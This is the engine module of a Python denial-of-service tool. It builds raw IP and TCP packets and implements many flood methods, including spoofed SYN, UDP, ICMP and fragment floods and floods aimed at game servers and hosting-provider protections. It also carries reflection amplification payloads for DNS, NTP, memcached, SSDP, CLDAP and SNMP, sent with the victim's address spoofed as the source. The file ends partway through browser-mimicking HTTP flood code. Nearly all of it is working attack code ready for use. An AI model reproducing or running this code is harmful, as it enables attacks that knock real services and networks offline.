"""engine.py - packet builders, L4 senders, L7 clients, engine objects.

Nothing here renders. Every engine exposes:
    start() / stop() / toggle_pause() / reset() / snapshot() -> dict
so the dashboard can poll it without knowing which layer is running.
"""

import asyncio
import multiprocessing as mp
import os
import random
import socket
import ssl
import struct
import threading
import time

IS_WIN = os.name == "nt"

# ----------------------------------------------------------------------------- checksums

def csum(data: bytes) -> int:
    """RFC 1071 one's complement sum, odd length zero-padded."""
    if len(data) & 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) | data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def _l4_csum(src: str, dst: str, proto: int, seg: bytes) -> int:
    pseudo = socket.inet_aton(src) + socket.inet_aton(dst) + struct.pack("!BBH", 0, proto, len(seg))
    return csum(pseudo + seg)

# ----------------------------------------------------------------------------- builders

# MSS 1460, SACK permitted, timestamps, NOP, window scale 7 -> 20 bytes, offset 10,
# identical in shape to a stock Linux client SYN.
TCP_OPTS = (
    b"\x02\x04\x05\xb4"
    + b"\x04\x02"
    + b"\x08\x0a" + b"\x00" * 8
    + b"\x01"
    + b"\x03\x03\x07"
)

FLAGS = {"syn": 0x02, "ack": 0x10, "rst": 0x04, "fin": 0x01, "psh": 0x18, "xmas": 0x29}

# option-block variants for the OVH / BGP / Godly raw TCP floods
TCP_OPTS_VARIANTS = (
    TCP_OPTS,
    b"\x02\x04\x05\xb4\x04\x02\x01\x01",
    b"\x02\x04\x05\xb4\x01\x03\x03\x07\x01\x01\x08\x0a" + b"\x00" * 8,
    b"",
)


def target_at(spec, rnd=random) -> str:
    """Resolve a plain IP or pick one host from a CIDR target per call."""
    if spec and "/" in spec:
        try:
            base, bits = spec.split("/", 1)
            bits = int(bits)
            ip = struct.unpack("!I", socket.inet_aton(base))[0]
            mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF
            host = rnd.getrandbits(32 - bits) if bits < 32 else 0
            return socket.inet_ntoa(struct.pack("!I", (ip & mask) | host))
        except Exception:
            return spec
    return spec


def build_ip(src: str, dst: str, proto: int, payload: bytes,
             ident: int = None, ttl: int = 64, frag: int = 0x4000) -> bytes:
    if ident is None:
        ident = random.getrandbits(16)
    total_len = 20 + len(payload)
    args = [0x45, 0, total_len, ident, frag, ttl, proto, 0,
            socket.inet_aton(src), socket.inet_aton(dst)]
    hdr = struct.pack("!BBHHHBBH4s4s", *args)
    args[7] = csum(hdr)
    return struct.pack("!BBHHHBBH4s4s", *args) + payload


def ip_fragments(src: str, dst: str, proto: int, payload: bytes, mtu: int = 1500):
    """Split into MTU-sized fragments, MF set on all but the last, 8-byte aligned."""
    max_data = (mtu - 20) & ~7
    ident = random.getrandbits(16)
    out = []
    offset = 0
    while offset < len(payload):
        chunk = payload[offset:offset + max_data]
        more = offset + len(chunk) < len(payload)
        frag = (0x2000 if more else 0) | (offset // 8)   # DF stays clear
        out.append(build_ip(src, dst, proto, chunk, ident=ident, frag=frag))
        offset += len(chunk)
    return out


def build_tcp(sport: int, dport: int, seq: int, ack: int, flags: int,
              window: int = 64240, options: bytes = TCP_OPTS) -> bytes:
    off = (20 + len(options)) // 4
    return struct.pack("!HHIIBBHHH", sport, dport, seq, ack, off << 4, flags, window, 0, 0) + options


def tcp_packet(src: str, dst: str, dport: int, flags: int, payload: bytes = b"",
               ttl: int = 64, window: int = 64240, options: bytes = TCP_OPTS,
               sport: int = None) -> bytes:
    if sport is None:
        sport = random.randint(1024, 65535)
    seg = build_tcp(sport, dport, random.getrandbits(32), random.getrandbits(32), flags,
                    window=window, options=options) + payload
    chk = _l4_csum(src, dst, 6, seg)
    seg = seg[:16] + struct.pack("!H", chk) + seg[18:]
    return build_ip(src, dst, 6, seg, ttl=ttl)


def build_udp(sport: int, dport: int, payload: bytes) -> bytes:
    return struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload


def icmp_echo(src: str, dst: str, size: int = 64) -> bytes:
    body = os.urandom(max(0, size - 8))
    pkt = struct.pack("!BBHHH", 8, 0, 0, random.getrandbits(16), 1) + body
    chk = csum(pkt)
    pkt = pkt[:2] + struct.pack("!H", chk) + pkt[4:]
    return build_ip(src, dst, 1, pkt)

# ----------------------------------------------------------------------------- amplification

AMP_PORTS = {"dns": 53, "ntp": 123, "memcached": 11211, "ssdp": 1900, "cldap": 389,
             "ripv1": 520, "snmp": 161, "portmap": 111, "netbios": 137,
             "wsdiscovery": 3702, "steam": 27015, "quake3": 27960,
             "chargen": 19, "qotd": 17}


def _ber(tag: int, val: bytes) -> bytes:
    n = len(val)
    if n < 0x80:
        ln = bytes([n])
    else:
        b = n.to_bytes((n.bit_length() + 7) // 8, "big")
        ln = bytes([0x80 | len(b)]) + b
    return bytes([tag]) + ln + val


def _ber_int(v: int) -> bytes:
    if v == 0:
        return _ber(0x02, b"\x00")
    b = v.to_bytes((v.bit_length() + 7) // 8, "big")
    if b[0] & 0x80:
        b = b"\x00" + b
    return _ber(0x02, b)


def encode_qname(name: str) -> bytes:
    out = b""
    for label in name.rstrip(".").split("."):
        if label:
            out += bytes([len(label)]) + label.encode("ascii", "ignore")
    return out + b"\x00"


def amp_payload(kind: str, cfg: dict, rnd=random) -> bytes:
    if kind == "dns":
        return (struct.pack("!HHHHHH", rnd.getrandbits(16), 0x0100, 1, 0, 0, 0)
                + encode_qname(cfg.get("amp_query") or ".")
                + struct.pack("!HH", int(cfg.get("amp_type") or 255), 1))
    if kind == "ntp":
        return b"\x17\x00\x03\x2a" + b"\x00" * 4                  # mode 7, MON_GETLIST_1
    if kind == "memcached":
        return b"stats\r\n"
    if kind == "ssdp":
        return (b"M-SEARCH * HTTP/1.1\r\n"
                b"HOST: 239.255.255.250:1900\r\n"
                b'MAN: "ssdp:discover"\r\n'
                b"MX: 1\r\n"
                b"ST: ssdp:all\r\n\r\n")
    if kind == "cldap":
        return bytes.fromhex(
            "3025020101632004000a01000a0100020100020100010100"
            "870b6f626a656374436c6173733000")
    if kind == "ripv1":
        return b"\x01\x01\x00\x00" + b"\x00" * 16
    if kind == "snmp":
        oid = bytes.fromhex("2b06010201")                        # 1.3.6.1.2.1
        varbind = _ber(0x30, _ber(0x06, oid) + _ber(0x05, b""))
        pdu = _ber(0xA5, _ber_int(rnd.getrandbits(16) or 1) + _ber_int(0)
                   + _ber_int(255) + _ber(0x30, varbind))
        return _ber(0x30, _ber_int(1) + _ber(0x04, b"public") + pdu)
    if kind == "portmap":
        return struct.pack("!9I", rnd.getrandbits(32), 0, 100000, 2, 4, 0, 0, 0, 0)
    if kind == "netbios":
        name = b"\x20CK" + b"A" * 30 + b"\x00"                   # wildcard NBSTAT
        return (struct.pack("!HHHHHH", rnd.getrandbits(16), 0, 1, 0, 0, 0)
                + name + struct.pack("!HH", 0x0021, 0x0001))
    if kind == "wsdiscovery":
        uid = "urn:uuid:%08x-%04x-%04x-%04x-%012x" % (
            rnd.getrandbits(32), rnd.getrandbits(16), rnd.getrandbits(16),
            rnd.getrandbits(16), rnd.getrandbits(48))
        return ('<?xml version="1.0" encoding="utf-8"?>'
                '<soap:Envelope xmlns:soap="http://www.w3.org/2003/05/soap-envelope"'
                ' xmlns:wsa="http://schemas.xmlsoap.org/ws/2004/08/addressing"'
                ' xmlns:wsd="http://schemas.xmlsoap.org/ws/2005/04/discovery">'
                '<soap:Header>'
                '<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>'
                '<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>'
                '<wsa:MessageID>%s</wsa:MessageID>'
                '</soap:Header><soap:Body><wsd:Probe/></soap:Body></soap:Envelope>' % uid
                ).encode()
    if kind == "steam":
        return b"\xff\xff\xff\xffTSource Engine Query\x00"
    if kind == "quake3":
        return b"\xff\xff\xff\xffgetstatus\x0a"
    if kind == "chargen":
        return b"\x00"
    if kind == "qotd":
        return b"\x21"
    raise ValueError(kind)

# ----------------------------------------------------------------------------- protocol payloads

ALNUM = "abcdefghijklmnopqrstuvwxyz0123456789"
RAKNET_MAGIC = bytes.fromhex("00ffff00fefefefefdfdfdfd12345678")
RDP_X224_CR = bytes.fromhex("030000130ee000000000000100080003000000")

SSH_BANNERS = (
    "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5",
    "SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.6",
    "SSH-2.0-OpenSSH_7.4",
    "SSH-2.0-OpenSSH_9.3 FreeBSD-20231003",
    "SSH-2.0-PuTTY_0.81",
    "SSH-2.0-libssh_0.10.6",
    "SSH-2.0-Paramiko_3.4.0 Python_3.11",
    "SSH-2.0-dropbear_2022.83",
    "SSH-2.0-Cisco-1.25",
    "SSH-2.0-RomSSH_1.0",
)


def parse_payload(text):
    """--payload value: plain text, or hex:0011aabb. None/empty -> None."""
    if text is None or text == "":
        return None
    if isinstance(text, bytes):
        return text
    if text.startswith("hex:"):
        try:
            return bytes.fromhex("".join(text[4:].split()))
        except ValueError:
            return None
    return text.encode("utf-8", "ignore")


def _varint(v: int) -> bytes:
    out = bytearray()
    while True:
        b = v & 0x7F
        v >>= 7
        if v:
            b |= 0x80
        out.append(b)
        if not v:
            return bytes(out)


def _mc_string(s: str) -> bytes:
    b = s.encode("utf-8", "ignore")
    return _varint(len(b)) + b


def mc_handshake_payload(host, port, rnd=random, login=False) -> bytes:
    """Minecraft Java handshake + status request (or login start) as one framed blob."""
    state = 2 if login else 1
    body = (_varint(0x00) + _varint(767) + _mc_string(str(host)) +
            struct.pack("!H", int(port) & 0xFFFF) + _varint(state))
    hs = _varint(len(body)) + body
    if login:
        name = "".join(rnd.choice(ALNUM) for _ in range(rnd.randint(3, 16)))
        lb = _varint(0x00) + _mc_string(name)
        return hs + _varint(len(lb)) + lb
    return hs + b"\x01\x00"


def openvpn_payload(rnd=random) -> bytes:
    # P_CONTROL_HARD_RESET_CLIENT_V2 (opcode 7 -> 0x38), occasionally V1/V3
    op = 0x38 if rnd.random() < 0.85 else rnd.choice((0x08, 0x50))
    return bytes([op]) + os.urandom(8) + b"\x00\x00\x00\x00" + b"\x00"


def samp_payload(ip, port, rnd=random) -> bytes:
    base = ("%s:%d" % (ip, port)).encode("ascii", "ignore")
    tail = bytes(rnd.choice(ALNUM.encode()) for _ in range(4))
    return rnd.choice((
        base + b"SAMP" + tail,
        b"\x0c" + base + b"SAMP" + tail,
        base + b"SAMP" + tail + b"\x00",
        base + b"rcon" + os.urandom(4),
    ))


def source_query_payload(rnd=random) -> bytes:
    return rnd.choice((
        b"\xff\xff\xff\xffTSource Engine Query\x00",
        b"\xff\xff\xff\xffTSource Engine Query\x00\xff\xff\xff\xff",
        b"\xff\xff\xff\xffU\xff\xff\xff\xff",
        b"\xff\xff\xff\xffV\xff\xff\xff\xff",
        b"\xff\xff\xff\xffW\x00\x00\x00\x00",
        b"\xff\xff\xff\xffgetinfo " + ("%08x" % rnd.getrandbits(32)).encode(),
        b"\xff\xff\xff\xffgetstatus",
    ))


def raknet_payload(rnd=random) -> bytes:
    tm = rnd.getrandbits(64).to_bytes(8, "big")
    guid = rnd.getrandbits(64).to_bytes(8, "big")
    v = rnd.randrange(4)
    if v == 0:      # 4.x unconnected ping
        return b"\x01" + tm + RAKNET_MAGIC + guid
    if v == 1:      # pre-4.0 32-bit timestamp
        return b"\x01" + tm[:4] + RAKNET_MAGIC + guid
    if v == 2:      # 0x02 variant
        return b"\x02" + tm + RAKNET_MAGIC + guid
    # 4.08i extra trailing field
    return b"\x01" + tm + RAKNET_MAGIC + guid + rnd.getrandbits(16).to_bytes(2, "big")


def fivem_payload(rnd=random) -> bytes:
    return rnd.choice((
        b"\xff\xff\xff\xffgetinfo " + ("%08x" % rnd.getrandbits(32)).encode(),
        b"\xff\xff\xff\xffgetstatus",
        b"\xff\xff\xff\xffgetchallenge " + ("%08x" % rnd.getrandbits(32)).encode(),
        b"\xff\xff\xff\xffTSource Engine Query\x00",
        b"CitizenFX" + rnd.getrandbits(32).to_bytes(4, "big") + os.urandom(rnd.randint(4, 32)),
    ))


def game_payload(ip, port, rnd=random) -> bytes:
    if rnd.random() < 0.45:
        return rnd.choice((source_query_payload(rnd), raknet_payload(rnd),
                           samp_payload(ip, port, rnd), fivem_payload(rnd),
                           b"\xff\xff\xff\xffgetstatus\x0a"))
    return os.urandom(rnd.randint(16, 96))


def discord_payload(rnd=random) -> bytes:
    if rnd.random() < 0.5:
        # STUN binding request, 20-byte header + attribute
        attr = bytes.fromhex("00060024") + os.urandom(36)
        return (struct.pack("!HH", 0x0001, len(attr)) + b"\x21\x12\xa4\x42" +
                os.urandom(12) + attr)
    # RTP-shaped media datagram with rotating seq/timestamp/SSRC
    hdr = (b"\x80\x78" + rnd.getrandbits(16).to_bytes(2, "big") +
           rnd.getrandbits(32).to_bytes(4, "big") + rnd.getrandbits(32).to_bytes(4, "big"))
    return hdr + os.urandom(rnd.randint(160, 900))


def ssh_banner(rnd=random) -> bytes:
    return (rnd.choice(SSH_BANNERS) + "\r\n").encode()


def rdp_payload(rnd=random) -> bytes:
    if rnd.random() < 0.5:
        return RDP_X224_CR
    cookie = "Cookie: mstshash=%s\r\n" % "".join(rnd.choice(ALNUM) for _ in range(8))
    x = b"\xe0\x00\x00\x00\x00\x00" + cookie.encode() + b"\x01\x00\x08\x00\x03\x00\x00\x00"
    x224 = bytes([len(x)]) + x
    return b"\x03\x00" + struct.pack("!H", 4 + len(x224)) + x224


def _fake_tls_hello(rnd=random) -> bytes:
    ciphers = os.urandom(rnd.randint(8, 24))
    body = (b"\x03\x03" + os.urandom(32) + b"\x00" + struct.pack("!H", len(ciphers)) +
            ciphers + b"\x01\x00" + b"\x00\x00\x00\x00")
    return b"\x16\x03\x01" + struct.pack("!H", len(body)) + body


def socket_payload(rnd=random) -> bytes:
    return rnd.choice((
        _fake_tls_hello(rnd),
        ("GET /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\n\r\n"
         % ("".join(rnd.choice(ALNUM) for _ in range(8)), rand_ip(rnd),
            rnd.choice(USER_AGENTS))).encode(),
        ssh_banner(rnd),
        RDP_X224_CR,
        b"\xff\xff\xff\xff" + os.urandom(rnd.randint(16, 64)),
        os.urandom(rnd.randint(64, 256)),
    ))

# ----------------------------------------------------------------------------- spoofing

def spoof_src(cfg, rnd=random) -> str:
    if cfg.get("src"):
        return cfg["src"]
    rng = cfg.get("src_range")
    if rng and "/" in rng:
        base, bits = rng.split("/")
        bits = int(bits)
        ip = struct.unpack("!I", socket.inet_aton(base))[0]
        mask = (0xFFFFFFFF << (32 - bits)) & 0xFFFFFFFF
        host = rnd.getrandbits(32 - bits) if bits < 32 else 0
        return socket.inet_ntoa(struct.pack("!I", (ip & mask) | host))
    while True:
        a = rnd.randint(1, 223)
        if a in (10, 127, 172, 192):
            continue
        return "%d.%d.%d.%d" % (a, rnd.randint(0, 255), rnd.randint(0, 255), rnd.randint(1, 254))


def load_reflectors(path):
    if not path or not os.path.exists(path):
        return []
    out = []
    with open(path, "r", encoding="utf-8", errors="ignore") as fh:
        for line in fh:
            line = line.strip()
            if line and not line.startswith("#"):
                out.append(line)
    return out

# ----------------------------------------------------------------------------- L4 worker

def _spin(one, sent, err, pause, batch=128):
    local = 0
    while True:
        for _ in range(batch):
            try:
                one()
                local += 1
            except OSError:
                with err.get_lock():
                    err.value += 1
        with sent.get_lock():
            sent.value += local
        local = 0
        if pause.value:
            while pause.value:
                time.sleep(0.05)


def _raw():
    s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
    return s


def l4_worker(cfg, sent, err, pause):
    method = cfg["method"]
    dst = cfg["target"]
    dport = cfg["port"]
    rnd = random.Random(os.getpid() ^ int(time.time() * 1000) & 0xFFFF)

    if method in FLAGS:
        sock = _raw()
        flags = FLAGS[method]
        payload = os.urandom(32) if method == "psh" else b""
        _spin(lambda: sock.sendto(
            tcp_packet(spoof_src(cfg, rnd), dst, dport, flags, payload), (dst, 0)),
            sent, err, pause)

    elif method == "tcp":
        def one():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.4)
            try:
                s.connect((target_at(dst, rnd), dport))
            finally:
                s.close()
        _spin(one, sent, err, pause)

    elif method == "udp":
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
        body = os.urandom(cfg.get("size") or 1200)
        _spin(lambda: sock.sendto(body, (target_at(dst, rnd), dport)), sent, err, pause)

    elif method == "udprand":
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
        bodies = [os.urandom(rnd.randint(64, 1400)) for _ in range(16)]
        def one():
            sock.sendto(bodies[rnd.randrange(16)], (target_at(dst, rnd), rnd.randint(1, 65535)))
        _spin(one, sent, err, pause)

    elif method == "tcp-moje":
        status = mc_handshake_payload(cfg.get("host_header") or dst, dport, rnd, login=False)
        login = mc_handshake_payload(cfg.get("host_header") or dst, dport, rnd, login=True)
        payloads = (status, status, login)
        def one():
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.4)
            try:
                s.connect((target_at(dst, rnd), dport))
                s.sendall(rnd.choice(payloads))
                try:
                    s.recv(512)
                except OSError:
                    pass
            finally:
                s.close()
        _spin(one, sent, err, pause)

    elif method in ("homehold", "openvpn", "udpcustom", "samp", "gmod",
                    "udpbypass", "udpbig", "raknet", "game", "fivem",
                    "udp-gbps", "udp-pps"):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1 << 22)
        if method == "udpcustom":
            body = parse_payload(cfg.get("payload")) or os.urandom(1024)
            _spin(lambda: sock.sendto(body, (target_at(dst, rnd), dport)), sent, err, pause)
        elif method == "udpbig":
            size = max(64, min(65507, cfg.get("size") or 1400))
            body = os.urandom(size)
            _spin(lambda: sock.sendto(body, (target_at(dst, rnd), dport)), sent, err, pause)
        elif method == "udp-gbps":
            size = max(64, min(65507, cfg.get("size") or 1472))
            bodies = [os.urandom(size) for _ in range(4)]
            _spin(lambda: sock.sendto(bodies[rnd.randrange(4)], (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "udp-pps":
            bodies = [os.urandom(rnd.randint(8, 64)) for _ in range(32)]
            def one():
                sock.sendto(bodies[rnd.randrange(32)], (target_at(dst, rnd), rnd.randint(1, 65535)))
            _spin(one, sent, err, pause)
        elif method == "udpbypass":
            bodies = [os.urandom(rnd.randint(32, 256)) for _ in range(32)]
            _spin(lambda: sock.sendto(bodies[rnd.randrange(32)], (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "homehold":
            bodies = [os.urandom(rnd.randint(64, 1024)) for _ in range(16)]
            _spin(lambda: sock.sendto(bodies[rnd.randrange(16)], (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "openvpn":
            bodies = [openvpn_payload(rnd) for _ in range(64)]
            _spin(lambda: sock.sendto(bodies[rnd.randrange(64)], (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "samp":
            _spin(lambda: sock.sendto(samp_payload(dst, dport, rnd), (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "gmod":
            _spin(lambda: sock.sendto(source_query_payload(rnd), (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "raknet":
            _spin(lambda: sock.sendto(raknet_payload(rnd), (target_at(dst, rnd), dport)),
                  sent, err, pause)
        elif method == "fivem":
            _spin(lambda: sock.sendto(fivem_payload(rnd), (target_at(dst, rnd), dport)),
                  sent, err, pause)
        else:  # game
            _spin(lambda: sock.sendto(game_payload(dst, dport, rnd), (target_at(dst, rnd), dport)),
                  sent, err, pause)

    elif method == "icmp":
        sock = _raw()
        size = cfg.get("size") or 64
        _spin(lambda: sock.sendto(icmp_echo(spoof_src(cfg, rnd), dst, size), (dst, 0)),
              sent, err, pause)

    elif method == "frag":
        sock = _raw()
        body = os.urandom(4000)
        def one():
            src = spoof_src(cfg, rnd)
            udp = build_udp(rnd.randint(1024, 65535), dport, body)
            for pkt in ip_fragments(src, dst, 17, udp):
                sock.sendto(pkt, (dst, 0))
        _spin(one, sent, err, pause, batch=32)

    elif method == "discord":
        sock = _raw()
        pools = [discord_payload(rnd) for _ in range(32)]
        def one():
            dip = target_at(dst, rnd)
            src = spoof_src(cfg, rnd)
            udp = build_udp(rnd.randint(1024, 65535), dport, pools[rnd.randrange(32)])
            sock.sendto(build_ip(src, dip, 17, udp), (dip, 0))
        _spin(one, sent, err, pause)

    elif method in ("tcpboom", "ovh", "socket", "tcp-godly", "tcprdp", "ssh",
                    "tcpbypass", "mcje"):
        sock = _raw()
        def one():
            dip = target_at(dst, rnd)
            src = spoof_src(cfg, rnd)
            ttl = 64
            opts = TCP_OPTS
            if method == "tcpboom":
                flags = rnd.choice((0x02, 0x10, 0x18))
                payload = b"" if flags == 0x02 else os.urandom(rnd.randint(0, 64))
                ttl = rnd.choice((54, 64, 128))
                opts = rnd.choice(TCP_OPTS_VARIANTS)
            elif method == "ovh":
                flags = rnd.choice((0x02, 0x10, 0x18, 0x04))
                payload = os.urandom(rnd.randint(0, 128))
                ttl = rnd.randint(40, 128)
                opts = rnd.choice(TCP_OPTS_VARIANTS)
            elif method == "socket":
                flags = 0x18
                payload = socket_payload(rnd)
            elif method == "tcp-godly":
                flags = 0x18
                payload = os.urandom(rnd.randint(64, 512))
                opts = rnd.choice(TCP_OPTS_VARIANTS)
            elif method == "tcprdp":
                flags = 0x18
                payload = rdp_payload(rnd)
            elif method == "ssh":
                flags = 0x18
                payload = ssh_banner(rnd)
            elif method == "tcpbypass":
                flags = rnd.choice((0x10, 0x18))
                payload = os.urandom(rnd.randint(0, 96))
            else:  # mcje
                flags = 0x18
                payload = mc_handshake_payload(dst, dport, rnd, login=rnd.random() < 0.4)
            sock.sendto(tcp_packet(src, dip, dport, flags, payload, ttl=ttl, options=opts), (dip, 0))
        _spin(one, sent, err, pause, batch=64)

    elif method.startswith("amp:"):
        kind = method.split(":", 1)[1]
        payload = amp_payload(kind, cfg)
        port = cfg.get("amp_port") or AMP_PORTS[kind]
        targets = load_reflectors(cfg.get("reflectors"))
        if not targets:
            raise SystemExit("no reflectors loaded - fill %s" % (cfg.get("reflectors") or "reflectors.txt"))
        sock = _raw()
        def one():
            refl = targets[rnd.randrange(len(targets))]
            rport = port
            if ":" in refl:
                refl, tail = refl.rsplit(":", 1)
                try:
                    rport = int(tail)
                except ValueError:
                    pass
            udp = build_udp(rnd.randint(1024, 65535), rport, payload)
            sock.sendto(build_ip(dst, refl, 17, udp), (refl, 0))   # src = victim
        _spin(one, sent, err, pause)

    else:
        raise SystemExit("unknown l4 method " + method)


L4_SOCKET_METHODS = {"tcp", "udp", "udprand", "tcp-moje", "homehold", "openvpn",
                     "udpcustom", "samp", "gmod", "udpbypass", "udpbig", "raknet",
                     "game", "fivem", "udp-gbps", "udp-pps"}
L4_RAW_PAYLOAD_METHODS = {"tcpboom", "ovh", "socket", "tcp-godly", "tcprdp",
                          "ssh", "tcpbypass", "mcje", "discord"}
RAW_METHODS = {"syn", "ack", "rst", "fin", "psh", "xmas", "icmp", "frag"} | L4_RAW_PAYLOAD_METHODS


def check_platform(method):
    if method.startswith("amp:") or method in RAW_METHODS:
        if IS_WIN:
            return ("Windows raw sockets block TCP data and non-local-source UDP "
                    "(MS KB 884487). Run this mode on Linux/WSL2 as root.")
        if hasattr(os, "geteuid") and os.geteuid() != 0:
            return "raw sockets need root: sudo python3 ddos.py ..."
    return None


class L4Engine:
    def __init__(self, cfg):
        self.cfg = cfg
        self.sent = mp.Value("L", 0)
        self.err = mp.Value("L", 0)
        self.pause = mp.Value("b", 0)
        self.procs = []
        self.t0 = None

    def start(self):
        self.t0 = time.time()
        self.procs = [mp.Process(target=l4_worker,
                                 args=(self.cfg, self.sent, self.err, self.pause),
                                 daemon=True)
                      for _ in range(self.cfg["workers"])]
        for p in self.procs:
            p.start()

    def toggle_pause(self):
        self.pause.value = 0 if self.pause.value else 1
        return bool(self.pause.value)

    def reset(self):
        with self.sent.get_lock():
            self.sent.value = 0
        with self.err.get_lock():
            self.err.value = 0
        self.t0 = time.time()

    def snapshot(self):
        alive = sum(1 for p in self.procs if p.is_alive())
        return {"sent": self.sent.value, "errors": self.err.value,
                "workers": self.cfg["workers"], "alive": alive,
                "paused": bool(self.pause.value), "elapsed": time.time() - (self.t0 or time.time())}

    def stop(self):
        for p in self.procs:
            p.terminate()
        for p in self.procs:
            p.join(timeout=1)

# ----------------------------------------------------------------------------- L7

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
ACCEPTS = ["text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
           "application/json, text/plain, */*", "*/*"]
LANGS = ["en-US,en;q=0.9", "en-GB,en;q=0.8", "de-DE,de;q=0.9,en;q=0.7", "fr-FR,fr;q=0.9,en;q=0.6"]
VERBS = ["GET", "POST", "HEAD", "PUT", "DELETE", "OPTIONS", "PATCH"]

CHROME_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
]
FIREFOX_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:133.0) Gecko/20100101 Firefox/133.0",
]
SEC_CH_UA = [
    '"Chromium";v="131", "Not_A Brand";v="24", "Google Chrome";v="131"',
    '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
    '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
]
REFERERS = [
    "https://www.google.com/", "https://www.bing.com/", "https://duckduckgo.com/",
    "https://www.reddit.com/", "https://t.co/", "https://www.facebook.com/",
    "https://news.ycombinator.com/", "https://github.com/", "https://www.youtube.com/",
]
PROFILE_METHODS = {"http-cf", "http-emulate", "http-raw", "tls", "browser", "httpsbypass"}
H2_METHODS = {"h2rapid"} | PROFILE_METHODS
FIREFOX_CIPHERS = ("ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
                   "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
                   "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384")


def rand_ip(rnd=random):
    while True:
        a = rnd.randint(1, 223)
        if a in (10, 127, 172, 192):
            continue
        return "%d.%d.%d.%d" % (a, rnd.randint(0, 255), rnd.randint(0, 255), rnd.randint(1, 254))


def _word(rnd, lo=4, hi=10):
    return "".join(rnd.choice(ALNUM) for _ in range(rnd.randint(lo, hi)))


def _cookie_header(jar):
    return "; ".join("%s=%s" % (k, v) for k, v in jar.items())


def _profile_path(cfg, rnd):
    path = cfg.get("path") or "/"
    return path + ("&" if "?" in path else "?") + "_=%08x" % rnd.getrandbits(32)


def _profile_name(m):
    if m == "http-emulate":
        return "firefox"
    if m == "http-raw":
        return "raw"
    return "chrome"


def build_profile_request(cfg, rnd=random, profile="chrome", jar=None) -> bytes:
    """Full browser-profile HTTP/1.1 request: Chrome / Firefox / raw shuffled."""
    jar = jar if jar is not None else {}
    path = _profile_path(cfg, rnd)
    method = "GET"
    if profile == "raw" and rnd.random() < 0.25:
        method = rnd.choice(("GET", "POST", "HEAD"))
    body = b""
    hdrs = []
    if profile == "firefox":
        hdrs += [
            ("Host", cfg["host_header"]),
            ("User-Agent", rnd.choice(FIREFOX_UAS)),
            ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"),
            ("Accept-Language", rnd.choice(LANGS)),
            ("Accept-Encoding", "gzip, deflate, br"),
            ("DNT", "1"),
            ("Upgrade-Insecure-Requests", "1"),
